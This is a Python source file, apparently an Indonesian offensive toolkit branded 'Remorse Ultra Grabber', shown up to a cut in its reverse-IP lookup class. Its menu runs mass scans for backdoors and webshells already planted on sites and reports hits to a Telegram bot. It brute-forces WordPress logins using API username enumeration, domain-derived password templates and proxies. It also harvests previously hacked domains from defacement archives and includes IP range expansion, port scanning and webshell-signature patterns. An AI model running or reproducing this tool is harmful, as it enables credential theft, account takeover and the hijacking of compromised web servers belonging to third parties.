import os
import sys
import time
import json
import logging
import socket
import requests
from bs4 import BeautifulSoup
from termcolor import colored
from multiprocessing.dummy import Pool
from urllib.parse import urlparse
import random
import platform
import threading
from multiprocessing.dummy import Pool as ThreadPool, Lock
from queue import Queue
from concurrent.futures import ThreadPoolExecutor
import re

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def pause(msg: str = "\nTekan Enter untuk kembali..."):
    try:
        input(msg)
    except (KeyboardInterrupt, EOFError):
        pass

def send_telegram_message(chat_id, bot_token, message):
    """Kirim pesan ke bot Telegram."""
    try:
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        params = {'chat_id': chat_id, 'text': message}
        response = requests.get(url, params=params)
        return response.json()
    except Exception as e:
        print(f"Error sending message to Telegram: {e}")
        return {'ok': False}

def read_backdoors():
    try:
        with open('list.json', 'r') as backdoor_file:
            backdoor_data = json.load(backdoor_file)
        if isinstance(backdoor_data, dict):
            return backdoor_data.get("backdoors", [])
        elif isinstance(backdoor_data, list):
            return backdoor_data
        else:
            print("Unexpected data structure in backdoor configuration file.")
            return []
    except FileNotFoundError:
        msg = 'Backdoor configuration file not found.'
        print(msg)
        logging.error(msg)
        return []
    except json.JSONDecodeError:
        msg = 'Error decoding the JSON file. Please check the format.'
        print(msg)
        logging.error(msg)
        return []
    except Exception as err:
        msg = f'Error reading backdoor configuration: {err}'
        print(msg)
        logging.error(msg)
        return []

def read_config():
    try:
        with open('config.json', 'r') as config_file:
            return json.load(config_file)
    except Exception as config_err:
        print('Error reading configuration:', config_err)
        sys.exit(1)

def check_domain(domain):
    try:
        socket.gethostbyname(domain)
        return True
    except socket.error:
        return False

def fix_url(url):
    url = url.strip()
    if url.endswith('/'):
        url = url[:-1]
    if '//' in url[url.find('//') + 2:]:
        url = url.replace('//', '/')
    if not url.endswith('/'):
        url += '/'
    return url

def exploit(url, chat_id, bot_token, backdoors):
    head = {'User-agent': 'Mozilla/5.0 (Linux; Android 11; M2010J19SI) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Mobile Safari/537.36'}

    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url

    for backdoor in backdoors:
        full_url = url + backdoor['path']
        for attempt in range(3):
            try:
                response = requests.get(full_url, headers=head, timeout=5)
                status_code = response.status_code

                if status_code == 200:
                    soup = BeautifulSoup(response.text, 'html.parser')
                    if backdoor['expected_string'] in soup.get_text():
                        vuln_url = full_url + '#' + backdoor['vuln_name']
                        print(colored(f'[Vuln]: {vuln_url} - Status Code: {status_code}', 'green'))

                        # kirim ke Telegram
                        vuln_message = f'[Vuln]: {vuln_url}'
                        telegram_response = send_telegram_message(chat_id, bot_token, vuln_message)
                        if telegram_response.get('ok'):
                            print(colored('Shell Message Telegram Successfully', 'cyan'))
                        else:
                            print(colored('Shell Message Telegram Failed', 'red'))

                        with open('expl0it-shell.txt', 'a') as f:
                            f.write(vuln_url + '\n')
                    else:
                        print(colored(f"[Not Vuln]: {full_url} - Status Code: {status_code}", 'cyan'))
                    break
                else:
                    print(colored(f"[Failed Request]: {full_url} - Status Code: {status_code}", 'red'))
                    break
            except requests.exceptions.RequestException as e:
                if attempt < 2:
                    time.sleep(5)
                else:
                    msg = f"[Request Error]: {full_url} - {str(e)}"
                    print(colored(msg, 'yellow'))
                    logging.error(msg)
                    break
            except Exception as err:
                msg = f"[Error]: {url} - {str(err)}"
                print(colored(msg, 'blue'))
                logging.error(msg)

# ---------------- WordPress Brute Force Functions ----------------

session = requests.Session()
pause_flag = threading.Event()
pause_flag.set()
lock = Lock()
LOGIN_PATHS = [
    "/wp-login.php",
    "/wordpress/wp-login.php",
    "/wp/wp-login.php",
    "/demo/wp-login.php",
    "/project/wp-login.php"
]
JSON_PATHS = [
    "/wp-json/wp/v2/users",
    "/wordpress/wp-json/wp/v2/users",
    "/wp/wp-json/wp/v2/users",
    "/demo/wp-json/wp/v2/users",
    "/project/wp-json/wp/v2/users"
]

def generate_sequential_numbers(start=1234):
    while True:
        yield str(start)
        start += 1

def replace_patterns(password, url, username, num_gen):
    domain = urlparse(url).netloc
    password = password.replace('[WPLOGIN]', username)
    password = password.replace('[DDOMAIN]', domain)
    password = password.replace('[DOMAIN]', domain.split('.')[0])
    password = password.replace('[UPPERALL]', domain.upper())
    password = password.replace('[UPPERONE]', domain.capitalize())
    password = password.replace('[LOWERALL]', domain.lower())
    password = password.replace('[LOWERONE]', domain[0].lower() + domain[1:])
    password = password.replace('[UPPERLOGIN]', username.capitalize())
    password = password.replace('[AZDOMAIN]', ''.join(c for c in domain if c.isalnum()))
    password = password.replace('[NUM]', next(num_gen))
    password = password.replace('[SPECIAL]', ''.join(random.choices('!@#$%^&*()', k=4)))
    password = password.replace('[MIXED]', ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=8)))
    password = password.replace('[REPEATED]', ''.join(random.choices('1234567890', k=4)))
    password = password.replace('[DATE]', random.choice(['2023', '2024', '2025']))
    password = password.replace('[RANDOM]', ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=6)))
    password = password.replace('[HEX]', ''.join(random.choices('abcdef0123456789', k=6)))
    return password

def detect_wordpress(url, proxies):
    """Detect if the given URL is running WordPress."""
    proxy = random.choice(proxies) if proxies else None
    indicators = [
        '/wp-login.php',
        '/wp-admin/',
        '/wp-content/',
        '/wp-includes/'
    ]
    for indicator in indicators:
        full_url = url + indicator
        try:
            response = session.get(full_url, timeout=1, proxies=proxy)
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'html.parser')
                title = soup.title.string if soup.title else ""
                if "WordPress" in title:
                    with lock:
                        with open('last_wordpress.txt', 'a', encoding='utf-8') as file:
                            file.write(f"{url}\n")
                    return True
        except requests.exceptions.RequestException:
            continue
    additional_paths = [
        "/wordpress/wp-login.php",
        "/wp/wp-login.php",
        "/demo/wp-login.php",
        "/project/wp-login.php"
    ]
    for path in additional_paths:
        full_url = url + path
        try:
            response = session.get(full_url, timeout=1, proxies=proxy)
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'html.parser')
                title = soup.title.string if soup.title else ""
                if "WordPress" in title:
                    with lock:
                        with open('last_wordpress.txt', 'a', encoding='utf-8') as file:
                            file.write(f"{url}\n")
                    return True
        except requests.exceptions.RequestException:
            continue
    return False

def check_wordpress_site(url, proxies):
    proxy = random.choice(proxies) if proxies else None
    for path in LOGIN_PATHS:
        full_url = url + path
        try:
            response = session.get(full_url, timeout=1, proxies=proxy)
            if response.status_code != 404:
                return full_url
        except requests.exceptions.RequestException:
            continue
    return None

def get_username_from_api(url, proxies):
    proxy = random.choice(proxies) if proxies else None
    for path in JSON_PATHS:
        full_url = url + path
        try:
            response = session.get(full_url, timeout=1, proxies=proxy)
            response.raise_for_status()
            users = response.json() if response.content else []
            return [user['slug'] for user in users] if isinstance(users, list) and users else ['admin']
        except requests.exceptions.RequestException:
            continue
    return ['admin']

def brute_force_wordpress(login_url, username, passwords, proxies, num_gen, domain_counter):
    for password in passwords:
        pause_flag.wait()
        password = replace_patterns(password, login_url, username, num_gen)
        print(f"[{domain_counter}] trying: {login_url}#{username}@{password} ", end="")
        login_data = {
            'log': username,
            'pwd': password,
            'wp-submit': 'Log In',
        }
        try:
            response = session.post(login_url, data=login_data, allow_redirects=False, timeout=2)
            if response.status_code == 302 and '/wp-admin/' in response.headers.get('Location', ''):
                print(colored("[SUCCESS]", 'green'))
                with lock:
                    with open('wordpress_login.txt', 'a', encoding='utf-8') as file:
                        file.write(f"{login_url}#{username}@{password}\n")
                return True
            else:
                print(colored("[FAILED]", 'red'))
        except:
            print(colored("[FAILED]", 'red'))
            continue
    return False

def process_domain(domain, passwords, proxies, domain_counter):
    urls = [f'https://{domain}', f'http://{domain}']
    wordpress_url = None
    
    for url in urls:
        if detect_wordpress(url, proxies):
            wordpress_url = url
            break

    if not wordpress_url:
        print(f"[{domain_counter}] {domain} Not WordPress site.")
        return None

    login_url = check_wordpress_site(wordpress_url, proxies)
    if not login_url:
        print(f"[{domain_counter}] {domain} : login url not found.")
        return None
    
    usernames = get_username_from_api(wordpress_url, proxies)
    for username in usernames:
        if brute_force_wordpress(login_url, username, passwords, proxies, generate_sequential_numbers(), domain_counter):
            return 'good'
    
    return None

def read_file_to_list(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8') as file:
            return file.read().splitlines()
    except IOError as e:
        print(f'Error reading file {file_path}: {e}')
        return []

def format_proxies(proxy_list):
    return [{"http": proxy, "https": proxy} for proxy in proxy_list]

def toggle_pause():
    if pause_flag.is_set():
        print("\nBruteforce Paused... Press Ctrl+N to Resume.")
        pause_flag.clear()
    else:
        print("\nResuming Bruteforce...")
        pause_flag.set()

def brute_force_all_domains(domains_file, passwords_file, proxies_file, thread_count):
    passwords = read_file_to_list(passwords_file)
    proxies = format_proxies(read_file_to_list(proxies_file)) if proxies_file else []
    processed_domains = set()
    domain_queue = Queue()
    domain_counter = 1

    try:
        with open(domains_file, 'r', encoding='utf-8') as file:
            lines = file.read().splitlines()
            for domain in lines:
                if domain not in processed_domains:
                    processed_domains.add(domain)
                    domain_queue.put(domain)
    except IOError as e:
        print(f'Error reading file {domains_file}: {e}')
        return

    def process_domain_wrapper(domain):
        return process_domain(domain, passwords, proxies, domain_counter)

    with ThreadPool(thread_count) as pool:
        while not domain_queue.empty():
            domain = domain_queue.get()
            pool.apply_async(process_domain_wrapper, (domain,))
            domain_counter += 1
        
        pool.close()
        pool.join()

def check_cve_and_cms(url):
    try:
        response = requests.get(url, timeout=10)
        response.raise_for_status()
        soup = BeautifulSoup(response.text, 'html.parser')
        cve_list = []
        cms_info = None

        # Check for CVE links
        for link in soup.find_all('a'):
            href = link.get('href')
            if href and 'CVE-' in href.upper():
                cve_list.append(href)

        # Detect CMS from meta generator
        meta_generator = soup.find('meta', attrs={'name': 'generator'})
        if meta_generator:
            cms_info = meta_generator.get('content')
        else:
            # Additional CMS detection methods
            cms_info = detect_cms_from_signatures(response.text, response.headers)

        return cve_list, cms_info, response.status_code
    except requests.exceptions.RequestException as e:
        return [], None, f"Error: {str(e)}"
    except Exception as e:
        return [], None, f"Error: {str(e)}"

def detect_cms_from_signatures(html_content, headers):
    
    # WordPress detection
    if '/wp-content/' in html_content or '/wp-includes/' in html_content:
        return 'WordPress'
    
    # Joomla detection
    if '/media/jui/' in html_content or '/media/system/' in html_content:
        return 'Joomla'
    
    # Drupal detection
    if 'sites/all/' in html_content or 'Drupal' in html_content:
        return 'Drupal'
    
    # Magento detection
    if '/static/frontend/' in html_content or 'Magento' in html_content:
        return 'Magento'
    
    # PrestaShop detection
    if '/themes/' in html_content and 'PrestaShop' in html_content:
        return 'PrestaShop'
    
    # OpenCart detection
    if 'catalog/view/theme' in html_content:
        return 'OpenCart'
    
    # Laravel detection (from headers)
    if 'laravel_session' in str(headers.get('Set-Cookie', '')):
        return 'Laravel'
    
    # React detection
    if 'react' in html_content.lower() or 'react-dom' in html_content.lower():
        return 'React'
    
    # Vue.js detection
    if 'vue.js' in html_content.lower() or '__vue__' in html_content.lower():
        return 'Vue.js'
    
    # Angular detection
    if 'ng-app' in html_content or 'angular' in html_content.lower():
        return 'Angular'
    
    # Static site detection
    if '<!DOCTYPE html>' in html_content and len(html_content) < 1000:
        return 'Static HTML'
    
    return 'Unknown'

def process_url_cms_cve(url, output_folder):
    """Process a single URL for CMS and CVE detection"""
    url = url.strip()
    
    # Add scheme if not present
    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url

    try:
        cve_list, cms_info, status_code = check_cve_and_cms(url)
        
        if isinstance(status_code, str):  # If there's an error
            print(colored(f"    [Error] {url} - {status_code}", 'red'))
            return
        
        cms_name = "unknown"
        if cms_info:
            # Clean CMS name
            cms_name = cms_info.split()[0].lower().replace(" ", "_").replace("/", "_").replace("-", "_")
            # Remove version numbers
            cms_name = re.sub(r'[0-9._]+$', '', cms_name)
            if not cms_name:
                cms_name = "unknown"
        
        status_color = 'green' if status_code == 200 else 'yellow'
        print(colored(f"    [Status {status_code}] {url} - CMS: {cms_name}", status_color))
        
        if cve_list:
            print(colored(f"        Found {len(cve_list)} CVE references", 'cyan'))
        
        # Save to CMS-specific file
        cms_filename = f"{output_folder}/cms_{cms_name}.txt"
        with open(cms_filename, 'a', encoding='utf-8') as cms_file:
            cms_file.write(f"{url}\n")
        
        # Save CVE information if found
        if cve_list:
            cve_filename = f"{output_folder}/cve_references.txt"
            with open(cve_filename, 'a', encoding='utf-8') as cve_file:
                cve_file.write(f"{url} - CVEs: {', '.join(cve_list)}\n")
                
    except Exception as e:
        print(colored(f"    [Error] {url} - {str(e)}", 'red'))


grab_count = 0  # Global counter

def update_title():
    if os.name == 'nt':
        os.system(f'title Remorse Ultra Grabber ｜ t.me/remorsecyberia ｜ Domain Grabbed : {grab_count}')
    else:
        # Linux/Mac terminal title
        print(f'\33]0;Remorse Ultra Grabber | Domain Grabbed : {grab_count}\a', end='', flush=True)

def print_grabber_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    update_title()
    print(colored("""
[Multi Mirror Grabber]                                       
    """, 'cyan'))

def log_domain(domain, source, tag, output):
    global grab_count
    grab_count += 1
    update_title()
    print(f"{colored('[', 'yellow')}{colored(source, 'cyan')}{colored(']', 'yellow')} {colored(f'[{tag}]', 'magenta')} {domain:<50}{colored(' -> grabbed', 'green')}")
    with open(output, "a") as f:
        f.write(domain + "\n")

def extract_and_write_urls(url, output, source, page_type):
    try:
        response = requests.get(url)
        response.raise_for_status()
        preg = re.findall(r'<td>([a-zA-Z0-9.-]+)', response.text)
        for domain in preg:
            if re.match(r'[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', domain):
                log_domain(domain, source, page_type, output)
    except requests.RequestException as e:
        print(f'{colored("Failed to fetch", "red")} {url}: {e}')

def scrape_haxor_zone(output):
    for page_type in ['special', 'onhold', '']:
        for page in range(50):
            if page_type == 'onhold':
                url = f'https://haxor.id/archive/onhold?page={page}'
            elif page_type == 'special':
                url = f'https://haxor.id/archive/special?page={page}'
            else:
                url = f'https://haxor.id/archive?page={page}'
            try:
                response = requests.get(url)
                response.raise_for_status()
                matches = re.findall(r'href=["\'](https?://.*?)["\']', response.text)
                for href_value in matches:
                    href_value = re.sub(r'^https?://', '', href_value)
                    href_value = re.sub(r'/.*', '', href_value)
                    tag = 'sp' if page_type == 'special' else 'oh' if page_type == 'onhold' else 'av'
                    log_domain(href_value, 'haxor-id', tag, output)
            except requests.RequestException as e:
                print(f'{colored("Failed to scrape", "red")} {url}: {e}')
    for page in range(1, 51):
        extract_and_write_urls(f'https://zone-xsec.com/archive/page={page}', output, 'zone-xsec', 'av')
        extract_and_write_urls(f'https://zone-xsec.com/onhold/page={page}', output, 'zone-xsec', 'oh')
        extract_and_write_urls(f'https://zone-xsec.com/special/page={page}', output, 'zone-xsec', 'sp')

def fetch_defacermirror(base_url, output, source_tag):
    for page_num in range(1, 51):
        url = f"{base_url}{page_num}"
        try:
            response = requests.get(url)
            response.raise_for_status()
            soup = BeautifulSoup(response.content, "html.parser")
            table = soup.find('table', class_='table table-hover table-sm text-center')
            if table:
                rows = table.find('tbody').find_all('tr')
                for row in rows:
                    columns = row.find_all('td')
                    if len(columns) >= 5:
                        url_column = columns[4].find('a')
                        if url_column:
                            domain = urlparse(url_column['href']).netloc
                            log_domain(domain, 'defmir', source_tag, output)
        except requests.RequestException as e:
            print(f"{colored('Failed to retrieve page', 'red')} {page_num}: {e}")

def fetch_defacer(page_type, output, tag):
    for page in range(1, 51):
        url = f"https://defacer.id/archive/{page_type}/{page}" if page_type else f"https://defacer.id/archive/{page}"
        try:
            response = requests.get(url, timeout=10)
            response.raise_for_status()
            soup = BeautifulSoup(response.text, "html.parser")
            table = soup.find("table", {"id": "resizable-table"})
            if not table:
                continue
            rows = table.find("tbody").find_all("tr")
            for row in rows:
                cols = row.find_all("td")
                if len(cols) >= 9:
                    raw_domain = cols[8].get_text(strip=True)
                    parsed = urlparse("http://" + raw_domain if not raw_domain.startswith("http") else raw_domain)
                    domain = parsed.netloc or parsed.path
                    if re.match(r"^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$", domain):
                        log_domain(domain, 'defacer-id', tag, output)
        except requests.RequestException as e:
            print(f"{colored('Failed to fetch', 'red')} {url}: {e}")

def domain_grabber():
    """Menu nomor 8 — Domain Grabber"""
    try:
        print_grabber_banner()
        output = 'grabbed_domains.txt'
        if os.path.exists(output):
            os.remove(output)
        
        print(colored("\n[+] Starting Domain Grabber...", 'green'))
        print(colored("[+] Sources: haxor.id, zone-xsec.com, defacermirror.com, defacer.id", 'cyan'))
        
        # Scrape from all sources
        scrape_haxor_zone(output)
        fetch_defacermirror("https://defacermirror.com/archive.php?page=", output, 'av')
        fetch_defacermirror("https://defacermirror.com/onhold.php?page=", output, 'oh')
        fetch_defacermirror("https://defacermirror.com/special.php?page=", output, 'sp')
        fetch_defacer("", output, "av")
        fetch_defacer("special", output, "sp")
        fetch_defacer("onhold", output, "oh")
        
        print(colored(f"\n[+] Grabbing complete! {grab_count} domains saved to '{output}'", 'green'))
        
    except KeyboardInterrupt:
        print(colored("\n[!] Process interrupted by user.", 'yellow'))
    except Exception as e:
        print(colored(f"[!] An error occurred: {e}", 'red'))
    finally:
        pause()
        main_menu()

def pr():
    try:
        list_file = input(' List file: ')
        config_data = read_config()
        chat_id = config_data["shell-f_config"]["chatid"]
        bot_token = config_data["shell-f_config"]["tokenbot"]

        backdoors = read_backdoors()

        with open(list_file, 'r') as url_file:
            url_list = url_file.read().splitlines()
            thread_count = min(len(url_list), 150)
            pool = Pool(thread_count)
            pool.starmap(exploit, [(url, chat_id, bot_token, backdoors) for url in url_list])
    except FileNotFoundError:
        print(colored(f'File {list_file} not found.', 'red'))
    except KeyboardInterrupt:
        print(colored('Process interrupted.', 'yellow'))
    except Exception as e:
        print(colored(f'An unexpected error occurred: {e}', 'red'))
    finally:
        pause()
        main_menu()

def wp_bruteforce():
    """Menu nomor 2 — WordPress Brute Forcer"""
    try:
        print(colored("\n[ WordPress Brute Forcer ]", 'cyan'))
        
        # Automatically detect bppw.txt in current directory
        current_directory = os.path.dirname(os.path.abspath(__file__))
        passwords_file = os.path.join(current_directory, 'bppw.txt')

        if not os.path.isfile(passwords_file):
            passwords_file = input('Please enter the path to the password file (default is bppw.txt): ')
            if not passwords_file:
                passwords_file = 'bppw.txt'
            if not os.path.isfile(passwords_file):
                print(colored("Error: Password file not found.", 'red'))
                pause()
                return

        domains_file = input('Please enter the path to the domains file: ')
        if not os.path.isfile(domains_file):
            print(colored("Error: Domains file not found.", 'red'))
            pause()
            return

        try:
            thread_count = int(input('Thread count: '))
        except ValueError:
            print(colored("Invalid thread count. Using default: 10", 'yellow'))
            thread_count = 10

        proxies_file = input('Please input the proxy file (optional, press Enter to skip): ')
        if proxies_file and not os.path.isfile(proxies_file):
            print(colored("Proxy file not found. Continuing without proxies.", 'yellow'))
            proxies_file = None

        print(colored("\nStarting WordPress Brute Force...", 'green'))
        print(colored("Press Ctrl+C to stop", 'yellow'))
        
        brute_force_all_domains(domains_file, passwords_file, proxies_file, thread_count)
        
    except KeyboardInterrupt:
        print(colored("\nProcess interrupted by user.", 'red'))
    except Exception as e:
        print(colored(f"An error occurred: {e}", 'red'))
    finally:
        pause()
        main_menu()

def cms_cve_scanner():
    """Menu nomor 3 — All CMS & CVE Scanner"""
    try:
        print(colored("\n[ All CMS & CVE Scanner ]", 'cyan'))
        
        input_file = input("Please input your List (e.g., sites.txt): ")
        
        if not os.path.isfile(input_file):
            print(colored(f"Error: File {input_file} not found.", 'red'))
            pause()
            return

        output_folder = "CveCms"
        
        # Create the CveCms folder if it doesn't exist
        if not os.path.exists(output_folder):
            os.makedirs(output_folder)
            print(colored(f"    Created output folder: {output_folder}", 'green'))

        # Input number of threads from user
        try:
            max_workers = int(input("    Enter the number of threads to use: "))
        except ValueError:
            print(colored("    Invalid thread count. Using default: 10", 'yellow'))
            max_workers = 10

        with open(input_file, 'r') as file:
            urls = file.readlines()

        print(colored(f"\n    Scanning {len(urls)} URLs with {max_workers} threads...", 'green'))
        print(colored("    Press Ctrl+C to stop\n", 'yellow'))

        # Process URLs with multithreading using the user-defined number of threads
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            list(executor.map(lambda url: process_url_cms_cve(url, output_folder), urls))

        print(colored(f"\n    Scan completed! Results saved in '{output_folder}' folder", 'green'))
        
    except KeyboardInterrupt:
        print(colored("\n    Process interrupted by user.", 'red'))
    except Exception as e:
        print(colored(f"    An error occurred: {e}", 'red'))
    finally:
        pause()
        main_menu()

# ---------------- Number 4 - Domain To Ip ---------------
def domain_to_ip():
    print("Domain To IP") 
    domain_list_file = input("Enter list Domains: ")
    try:
        with open(domain_list_file) as f:
            domains = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print("\033[91mFile not found:", domain_list_file)  # Red color
        return
    thread_count = int(input("Recommended Threads 300\nEnter number of threads: "))
    try:
        with open('ips.txt', 'a') as ips_file:  # Open in append mode
            with ThreadPoolExecutor(max_workers=thread_count) as executor:
                futures = []
                for domain in domains:
                    futures.append(executor.submit(convert_domain_to_ip, domain, ips_file))
                    print("\033[96mProcessing domain:", domain)
                for future in futures:
                    future.result()  # Wait for the task to complete
    except Exception as e:
        print("Error:", e)  # Red color
    print("Task Completed. Returning to the main menu...")  # Cyan color
    main_menu()  # Return to main menu

def convert_domain_to_ip(domain, ips_file):
    try:
        if domain.startswith('http://'):
            domain = domain.replace('http://', '')
        elif domain.startswith('https://'):
            domain = domain.replace('https://', '')
        if 'www.' in domain:
            domain = domain.replace('www.', '')
        domain = domain.rstrip('/')
        ip = socket.gethostbyname(domain)
        print("\033[92m" + f"{domain} -> {ip}")  # Green color
        ips_file.write(ip + '\n')  # Write IP to ips.txt
        ips_file.flush()  # Flush the buffer to ensure immediate write
    except Exception as e:
        print("\033[91mError:", e)  # Red color

# ---------------- Number 5 - Ip Range ---------------

def range_ips():
    print("Range IP")  
    file_name = input("Enter the file name containing the list of IPs: ")
    ips = []
    try:
        with open(file_name, 'r') as file:
            for line in file:
                ip = line.strip()
                for i in range(0, 255):
                    ip_range = '{0}.{1}.{2}.{3}'.format(*ip.split('.'), str(i))
                    print("\033[92m" + ip_range)  # Green color
                    ips.append(ip_range)
                    # Save IP range to file immediately
                    with open('ips_ranged.txt', 'a') as f:
                        f.write(ip_range + '\n')
        print("\033[96m\nSuccessfully created 'ips_ranged.txt' with IP ranges.")
    except Exception as e:
        print("Error:", e)
    input("Task Completed. Press Enter to return to the main menu...")
    main_menu()

# ---------------- Number 6 - Webshell Alive Or Dead Checker ---------------

def webshell_detector():
    file_name = input("Enter the file name with URLs to check: ")

    # Disable SSL warnings permanently
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    # Webshell detection patterns
    webshell_patterns = {
        'malicious_functions': [
            r'eval\s*\(\s*\$_([A-Z_]+)\s*\[',
            r'system\s*\(\s*\$_([A-Z_]+)\s*\[',
            r'exec\s*\(\s*\$_([A-Z_]+)\s*\[',
            r'base64_decode\s*\(\s*\$_([A-Z_]+)\s*\[',
            r'assert\s*\(\s*\$_([A-Z_]+)\s*\[',
        ],
        'obfuscated_code': [
            r'eval\s*\(\s*base64_decode\s*\([^)]+\)\s*\)',
            r'gzinflate\s*\(\s*base64_decode\s*\([^)]+\)\s*\)',
        ],
        'known_shells': [
            r'c99shell', r'r57shell', r'b374k', r'wso_', r'phpspy',
            r'ShellExecute', r'CommandExecute', r'FileManager',
        ],
        'command_execution': [
            r'\$_([A-Z_]+)\s*\[\s*[\'\"](cmd|command|exec)[\'\"]',
        ],
        'file_management': [
            r'\$_([A-Z_]+)\s*\[\s*[\'\"](file|upload)[\'\"]',
            r'move_uploaded_file',
        ]
    }

    # Common legitimate pages that might trigger false positives
    false_positive_indicators = [
        'wp-admin', 'wp-login', 'administrator', 'user/login',
        'admin/login', 'login.php', 'admin.php', 'cpanel',
        'wordpress', 'joomla', 'drupal', 'magento'
    ]

    with open(file_name, 'r', errors='ignore') as f:
        lines = f.readlines()

    detected_shells = 0

    for line in lines:
        line = line.strip()
        if not line:
            continue
            
        if not line.startswith(('http://', 'https://')):
            url_to_check = 'http://' + line
        else:
            url_to_check = line

        # Skip if it's clearly a legitimate admin page
        skip_check = False
        for fp in false_positive_indicators:
            if fp in url_to_check.lower():
                print(f"[SKIP] {url_to_check} - Legitimate admin page")
                skip_check = True
                break
        
        if skip_check:
            continue

        try:
            response = requests.get(url_to_check, verify=False, timeout=10)
            
            if response.status_code == 200:
                content = response.text
                detected_patterns = []
                
                # Check for webshell patterns in content
                for pattern_type, patterns in webshell_patterns.items():
                    for pattern in patterns:
                        try:
                            if re.search(pattern, content, re.IGNORECASE):
                                detected_patterns.append(pattern_type)
                                break  # Only count once per pattern type
                        except re.error as e:
                            continue
                
                # Only flag as webshell if we find multiple strong indicators
                if len(detected_patterns) >= 2:
                    print(colored(f"[WEBSHELL DETECTED] {url_to_check}", 'red'))
                    print(colored(f"    Patterns: {', '.join(detected_patterns)}", 'yellow'))
                    with open("detected_webshells.txt", "a") as f:
                        f.write(f"{url_to_check} | Patterns: {', '.join(detected_patterns)}\n")
                    detected_shells += 1
                elif detected_patterns:
                    print(f"[SUSPICIOUS] {url_to_check} - Patterns: {', '.join(detected_patterns)}")
                else:
                    print(f"[DEAD] {url_to_check}")
                    
            else:
                print(f"[ERROR] {url_to_check} > {response.status_code}")
                
        except requests.exceptions.Timeout:
            print(f"[TIMEOUT] {url_to_check}")
        except requests.exceptions.RequestException as e:
            print(f"[ERROR] {url_to_check} > {str(e)}")

    print(colored(f"\nDetection completed! Found {detected_shells} potential webshells.", 'cyan'))
    if detected_shells > 0:
        print(colored("High-confidence results saved to 'detected_webshells.txt'", 'green'))
    
    input("\nPress Enter to return to the main menu...")
    main_menu()

# ---------------- Number 7 - Ip Live Checker ---------------
def ip_live_checker():
    file_name = input("Enter the file name with IPs to check: ")

    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    with open(file_name, 'r', errors='ignore') as f:
        lines = f.readlines()

    live_ips = 0
    total_checked = 0

    print(colored("\n[ IP Live Checker Started ]", 'cyan'))
    print(colored("Checking IP addresses...\n", 'yellow'))

    for line in lines:
        line = line.strip()
        if not line:
            continue

        total_checked += 1
        ip = line.split()[0] if ' ' in line else line  # Take only first part if there's space

        # Remove ports if present
        if ':' in ip:
            ip = ip.split(':')[0]

        # Validate IP format
        try:
            socket.inet_aton(ip)
        except socket.error:
            print(f"[INVALID] {ip} > Not a valid IP address")
            continue

        # Common ports to check
        common_ports = [80, 443, 22, 21, 25, 53, 110, 143, 993, 995, 8080, 8443]
        
        open_ports = []
        
        for port in common_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((ip, port))
                sock.close()
                
                if result == 0:
                    open_ports.append(str(port))
                    
            except socket.gaierror:
                print(f"[DNS ERROR] {ip} > Cannot resolve hostname")
                break
            except socket.error:
                continue

        if open_ports:
            status = colored("LIVE", 'green')
            ports_info = f"Open ports: {', '.join(open_ports)}"
            print(f"[{status}] {ip} > {ports_info}")
            
            with open("live_ips.txt", "a") as f:
                f.write(f"{ip} | Open ports: {', '.join(open_ports)}\n")
            
            live_ips += 1
        else:
            print(f"[DEAD] {ip} > No open ports found")

    print(colored(f"\nScan completed! {live_ips}/{total_checked} IPs are live.", 'cyan'))
    if live_ips > 0:
        print(colored("Live IPs saved to 'live_ips.txt'", 'green'))
    
    input("\nPress Enter to return to the main menu...")
    main_menu()

# --------------- Fitur Reverse IP (Menu 9) ---------------
import threading
import contextlib
from concurrent.futures import ThreadPoolExecutor, as_completed

class ReverseIP:
    def __init__(self):
        self.results = []
        self.lock = threading.Lock()
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36'
        ]
    
    def get_user_agent(self):
        """Get random user agent"""
        return random.choice(self.user_agents)
    
    def extract_domain(self, url):
        """Extract domain from URL"""
        try:
            parsed = urlparse(url if '://' in url else 'http://' + url)
            domain = parsed.netloc or parsed.path.split('/')[0]
            # Remove port if present
            domain = domain.split(':')[0]
            # Remove www prefix
            if domain.startswith('www.'):
                domain = domain[4:]
            return domain
        except:
            return url
    
    def save_domain(self, domain, output_file='reversed_domains.txt'):
        """Save domain to file"""
        if domain and domain not in self.results:
            self.results.append(domain)
            with open(output_file, 'a', encoding='utf-8') as f:
                f.write(f"http://{domain}\n")
            return True
        return False
    
    def rapiddns_reverse(self, ip):
        """Reverse IP using RapidDNS"""
        try:
            time.sleep(random.uniform(0.2, 1.0))
            url = f"https://rapiddns.io/sameip/{ip}?full=1"
            headers = {'User-Agent': self.get_user_agent()}
            response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
